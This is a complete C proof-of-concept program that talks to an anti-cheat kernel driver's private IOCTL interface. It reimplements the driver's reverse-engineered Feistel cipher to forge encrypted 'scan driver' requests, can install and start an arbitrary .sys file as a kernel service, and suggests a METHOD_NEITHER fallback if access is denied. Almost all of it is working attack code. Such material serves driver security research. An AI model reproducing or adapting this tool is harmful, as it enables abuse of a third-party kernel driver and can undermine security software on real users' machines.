#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

/*
 * PoC for IOCTL 0x8000C00C - Anti-cheat kernel driver
 *
 * Modes:
 *   -d <DevicePath>     : Driver already loaded, open existing device
 *   -i <SysPath> <Name> : Install, start, then cleanup on exit
 *
 *   Both require <TargetDriver.sys> as the last argument.
 *
 * Cipher: Custom 18-round Feistel (Pi XOR GUID key schedule, ECB mode)
 */

#define IOCTL_GET_CHALLENGE CTL_CODE(0x8000, 0x3001, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_SCAN_DRIVER   CTL_CODE(0x8000, 0x3003, METHOD_BUFFERED, FILE_ANY_ACCESS)

static const DWORD PI[18] = {
    0x243F6A88, 0x85A308D3, 0x13198A2E, 0x03707344,
    0xA4093822, 0x299F31D0, 0x082EFA98, 0xEC4E6C89,
    0x452821E6, 0x38D01377, 0xBE5466CF, 0x34E90C6C,
    0xC0AC29B7, 0xC97C50DD, 0x3F84D5B5, 0xB5470917,
    0x9216D5D9, 0x8979FB1B
};

static const DWORD ORIG_T[1024] = {
    #include "sm4_tables.h"
};

static DWORD CipherKey[18];
static DWORD T[1024];

static const BYTE GUID_STR[] = "a7b863b0-61b0-4825-a7d4-d93c6a2fad6e";

static DWORD t_mix(DWORD x)
{
    BYTE b0 = (BYTE)(x);
    BYTE b1 = (BYTE)(x >> 8);
    BYTE b2 = (BYTE)(x >> 16);
    BYTE b3 = (BYTE)(x >> 24);
    return T[b0 + 768] + (T[b1 + 512] ^ (T[b3] + T[b2 + 256]));
}

static void key_expand(DWORD* key, DWORD in0, DWORD in1, DWORD* out0, DWORD* out1)
{
    DWORD s[16];
    s[0] = key[0] ^ in0;
    s[1] = in1 ^ key[1] ^ t_mix(s[0]);
    for (int i = 2; i <= 15; i++)
        s[i] = s[i - 2] ^ key[i] ^ t_mix(s[i - 1]);
    *out1 = s[14] ^ key[16] ^ t_mix(s[15]);
    *out0 = s[15] ^ key[17];
}

static void block_encrypt(DWORD in0, DWORD in1, DWORD* out0, DWORD* out1)
{
    /*
     * Encryption inverts the driver's block cipher (sub_140001594):
     *   Driver (decrypt): s[i] = s[i-2] ^ key[17-i] ^ T(s[i-1]), keys [17..2,0,1]
     *   Encryption:       s[i] = s[i+2] ^ key[17-i] ^ T(s[i+1]), keys [0,1,2..17]
     *
     * Given plaintext (out0, out1) = (s[15]^key[0], s[14]^key[1]^T(s[15])):
     *   s[15] = out0 ^ key[0]
     *   s[14] = out1 ^ key[1] ^ T(s[15])
     *   s[i-2] = s[i] ^ key[17-i] ^ T(s[i-1]) for i=15..2
     *   ciphertext = (s[0]^key[17], s[1]^key[16]^T(s[0]))
     */
    DWORD s[16];
    s[15] = in0 ^ CipherKey[0];
    s[14] = in1 ^ CipherKey[1] ^ t_mix(s[15]);
    for (int i = 15; i >= 2; i--)
        s[i - 2] = s[i] ^ CipherKey[17 - i] ^ t_mix(s[i - 1]);
    *out0 = s[0] ^ CipherKey[17];
    *out1 = s[1] ^ CipherKey[16] ^ t_mix(s[0]);
}

static void hexdump(const char* label, const BYTE* data, DWORD len)
{
    printf("[DBG] %s (%u bytes): ", label, len);
    for (DWORD i = 0; i < len; i++) printf("%02X", data[i]);
    printf("\n");
}
static void hexdump_dwords(const char* label, const DWORD* data, int count)
{
    printf("[DBG] %s (%d DWORDs): ", label, count);
    for (int i = 0; i < count; i++) printf("%08X ", data[i]);
    printf("\n");
}

static void init_cipher(void)
{
    memcpy(CipherKey, PI, sizeof(CipherKey));
    memcpy(T, ORIG_T, sizeof(T));

    hexdump_dwords("PI before GUID XOR", CipherKey, 18);

    /* XOR 72 bytes of PI with GUID cyclically */
    for (int j = 0, v16 = 0; j < 72; j += 4, v16 = (v16 + 4) % 36) {
        DWORD g = (GUID_STR[v16] << 24) | (GUID_STR[(v16 + 1) % 36] << 16) |
                  (GUID_STR[(v16 + 2) % 36] << 8) | GUID_STR[(v16 + 3) % 36];
        CipherKey[j / 4] ^= g;
    }

    hexdump_dwords("CipherKey after GUID XOR", CipherKey, 18);

    /* Expand key buffer: 72 bytes -> 72 bytes (9 iterations, 8 bytes each) */
    DWORD a = 0, b = 0;
    for (int i = 0; i < 72; i += 8) {
        DWORD out_a, out_b;
        key_expand(CipherKey, a, b, &out_a, &out_b);
        CipherKey[i / 4] = out_a;
        CipherKey[i / 4 + 1] = out_b;
        a = out_a;
        b = out_b;
    }

    hexdump_dwords("CipherKey after expansion", CipherKey, 18);
    printf("[DBG] State after key expand: a=0x%08X b=0x%08X\n", a, b);

    /* Expand T-table: 4096 bytes, 512 iterations of 8 bytes each */
    int idx = 4;
    do {
        for (int inner = 0; inner < 128; inner++) {
            key_expand(CipherKey, a, b, &T[idx / 4 - 1], &T[idx / 4]);
            a = T[idx / 4 - 1];
            b = T[idx / 4];
            idx += 8;
        }
    } while (idx < 4100);

    hexdump_dwords("T[0..7] after expansion", T, 8);
    hexdump_dwords("T[1020..1023] after expansion", T + 1020, 4);
}

static void ecb_encrypt(const BYTE* pt, DWORD ptLen, BYTE* ct)
{
    DWORD blocks = ptLen / 8;
    for (DWORD i = 0; i < blocks; i++) {
        DWORD p0 = *(DWORD*)(pt + i * 8);
        DWORD p1 = *(DWORD*)(pt + i * 8 + 4);
        p0 = _byteswap_ulong(p0);
        p1 = _byteswap_ulong(p1);
        DWORD c0, c1;
        block_encrypt(p0, p1, &c0, &c1);
        c0 = _byteswap_ulong(c0);
        c1 = _byteswap_ulong(c1);
        *(DWORD*)(ct + i * 8) = c0;
        *(DWORD*)(ct + i * 8 + 4) = c1;
        if (i < 3) {
            char label[64];
            sprintf(label, "block %u plain (byteswapped)", i);
            hexdump_dwords(label, &p0, 1);
            hexdump_dwords(label + 20, &p1, 1);
            sprintf(label, "block %u cipher (byteswapped back)", i);
            hexdump_dwords(label, &c0, 1);
            hexdump_dwords(label + 20, &c1, 1);
        }
    }
}

static void base64_encode(const BYTE* in, DWORD inLen, CHAR* out, DWORD* outLen)
{
    static const CHAR* b64 = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    DWORD j = 0;
    for (DWORD i = 0; i < inLen; i += 3) {
        int b0 = in[i], b1 = (i + 1 < inLen) ? in[i + 1] : 0;
        int b2 = (i + 2 < inLen) ? in[i + 2] : 0;
        out[j++] = b64[(b0 >> 2) & 0x3F];
        out[j++] = b64[((b0 << 4) | (b1 >> 4)) & 0x3F];
        out[j++] = (i + 1 < inLen) ? b64[((b1 << 2) | (b2 >> 6)) & 0x3F] : '=';
        out[j++] = (i + 2 < inLen) ? b64[b2 & 0x3F] : '=';
    }
    *outLen = j;
}

static int send_ioctls(HANDLE hDev, const char* targetName)
{
    DWORD  retLen;
    BYTE   out[32];
    BYTE   challenge[16];

    ZeroMemory(out, sizeof(out));
    if (!DeviceIoControl(hDev, IOCTL_GET_CHALLENGE, NULL, 0, out, 16, &retLen, NULL)) {
        printf("[-] Get challenge failed: %u\n", GetLastError());
        return 1;
    }
    memcpy(challenge, out, 16);
    printf("[+] Challenge: ");
    for (int i = 0; i < 16; i++) printf("%02X", challenge[i]);
    printf("\n");

    size_t nameLen = strlen(targetName);
    if (nameLen > 0x3F) { printf("[-] Name too long\n"); return 1; }
    DWORD ptSize = 0x14 + (DWORD)nameLen + 1;
    if (ptSize < 0x54) ptSize = 0x54;
    ptSize = (ptSize + 7) & ~7;

    BYTE* pt = (BYTE*)calloc(1, ptSize);
    memcpy(pt, challenge, 16);
    *(DWORD*)(pt + 0x10) = (DWORD)nameLen;
    memcpy(pt + 0x14, targetName, nameLen + 1);

    hexdump("pt before encrypt", pt, ptSize);

    init_cipher();

    DWORD ctSize = ptSize;
    BYTE* ct = (BYTE*)calloc(1, ctSize);
    ecb_encrypt(pt, ctSize, ct);

    hexdump("ct after encrypt", ct, ctSize);

    CHAR b64[8192];
    DWORD b64Len;
    base64_encode(ct, ctSize, b64, &b64Len);
    b64[b64Len] = 0;

    printf("[*] Target: %s\n", targetName);
    printf("[*] B64 (%u chars): %s\n", b64Len, b64);

    ZeroMemory(out, sizeof(out));
    BOOL ok = DeviceIoControl(hDev, IOCTL_SCAN_DRIVER, b64, b64Len, out, b64Len, &retLen, NULL);
    DWORD err = GetLastError();

    if (ok) {
        printf("[+] SUCCESS - call sites recorded\n");
    } else {
        printf("[-] FAILED (err=0x%X / %u)\n", err, err);
        if (err == 5)
            printf("    ERROR_ACCESS_DENIED\n");
        else if (err == 1168 || err == 0xC0000225)
            printf("    STATUS_NOT_FOUND\n");
        else if (err == 87 || err == 0xC000000D)
            printf("    STATUS_INVALID_PARAMETER\n");
        else if (err == 23 || err == 0xC000003E)
            printf("    STATUS_DATA_ERROR (decryption/challenge mismatch)\n");
        else if (err == 1223)
            printf("    STATUS_CANCELLED\n");
        printf("[*] Tip: try METHOD_NEITHER fallback if access denied\n");
    }

    free(pt); free(ct);
    return ok ? 0 : 1;
}

static void print_usage(const char* exe)
{
    printf("Usage:\n");
    printf("  %s -d <DevicePath> <TargetDriver.sys>\n", exe);
    printf("  %s -i <DriverSysPath> <ServiceName> <TargetDriver.sys>\n\n", exe);
    printf("  -d   Driver already loaded; open existing device\n");
    printf("  -i   Install, start, and unload driver on exit\n\n");
    printf("Examples:\n");
    printf("  %s -d \\\\.\\kernel_utility_driver my_target.sys\n", exe);
    printf("  %s -i C:\\drv\\myac.sys AntiCheatDrv my_target.sys\n", exe);
}

int main(int argc, char* argv[])
{
    if (argc < 4) {
        print_usage(argv[0]);
        return 1;
    }

    int   modeInstall = 0;
    char *devicePath  = NULL;
    char *sysPath     = NULL;
    char *serviceName = NULL;
    char *targetName  = NULL;
    int   argIdx = 1;

    if (strcmp(argv[argIdx], "-d") == 0) {
        modeInstall = 0;
        argIdx++;
        if (argc - argIdx < 2) { print_usage(argv[0]); return 1; }
        devicePath = argv[argIdx++];
        targetName = argv[argIdx++];
    } else if (strcmp(argv[argIdx], "-i") == 0) {
        modeInstall = 1;
        argIdx++;
        if (argc - argIdx < 3) { print_usage(argv[0]); return 1; }
        sysPath     = argv[argIdx++];
        serviceName = argv[argIdx++];
        targetName  = argv[argIdx++];
    } else {
        print_usage(argv[0]);
        return 1;
    }

    HANDLE      hDev      = INVALID_HANDLE_VALUE;
    SC_HANDLE   hSCM      = NULL;
    SC_HANDLE   hSvc      = NULL;
    int         exitCode  = 1;

    /* --- install mode: load the driver --- */
    if (modeInstall) {
        printf("[*] Installing service '%s' -> %s\n", serviceName, sysPath);
        hSCM = OpenSCManager(NULL, NULL, SC_MANAGER_CREATE_SERVICE);
        if (!hSCM) { printf("[-] OpenSCManager failed: %u\n", GetLastError()); goto cleanup; }

        hSvc = CreateServiceA(hSCM, serviceName, serviceName,
            SERVICE_START | SERVICE_STOP | DELETE,
            SERVICE_KERNEL_DRIVER, SERVICE_DEMAND_START, SERVICE_ERROR_IGNORE,
            sysPath, NULL, NULL, NULL, NULL, NULL);
        if (!hSvc) {
            DWORD err = GetLastError();
            if (err == ERROR_SERVICE_EXISTS) {
                printf("[*] Service already exists, opening\n");
                hSvc = OpenServiceA(hSCM, serviceName, SERVICE_START | SERVICE_STOP | DELETE);
                if (!hSvc) { printf("[-] OpenService failed: %u\n", GetLastError()); goto cleanup; }
            } else {
                printf("[-] CreateService failed: %u\n", err);
                goto cleanup;
            }
        }

        if (!StartServiceA(hSvc, 0, NULL)) {
            DWORD err = GetLastError();
            if (err == ERROR_SERVICE_ALREADY_RUNNING) {
                printf("[*] Service already running\n");
            } else {
                printf("[-] StartService failed: %u\n", err);
                goto cleanup;
            }
        } else {
            printf("[+] Service started\n");
        }

        /* Build device path \\.\<ServiceName> */
        char devBuf[260];
        snprintf(devBuf, sizeof(devBuf), "\\\\.\\%s", serviceName);
        devicePath = devBuf;
    }

    /* --- open device --- */
    printf("[*] Opening device: %s\n", devicePath);
    hDev = CreateFileA(devicePath, GENERIC_READ | GENERIC_WRITE,
        FILE_SHARE_READ | FILE_SHARE_WRITE, NULL, OPEN_EXISTING, 0, NULL);
    if (hDev == INVALID_HANDLE_VALUE) {
        printf("[-] Open device failed: %u\n", GetLastError());
        goto cleanup;
    }
    printf("[+] Device opened\n");

    /* --- send IOCTLs --- */
    exitCode = send_ioctls(hDev, targetName);

cleanup:
    if (hDev != INVALID_HANDLE_VALUE) CloseHandle(hDev);

    /* --- install mode: unload the driver --- */
    if (modeInstall && hSvc) {
        SERVICE_STATUS ss;
        if (ControlService(hSvc, SERVICE_CONTROL_STOP, &ss)) {
            printf("[+] Service stopped\n");
        }
        if (DeleteService(hSvc)) {
            printf("[+] Service deleted\n");
        }
        CloseServiceHandle(hSvc);
    }
    if (hSCM) CloseServiceHandle(hSCM);

    return exitCode;
}
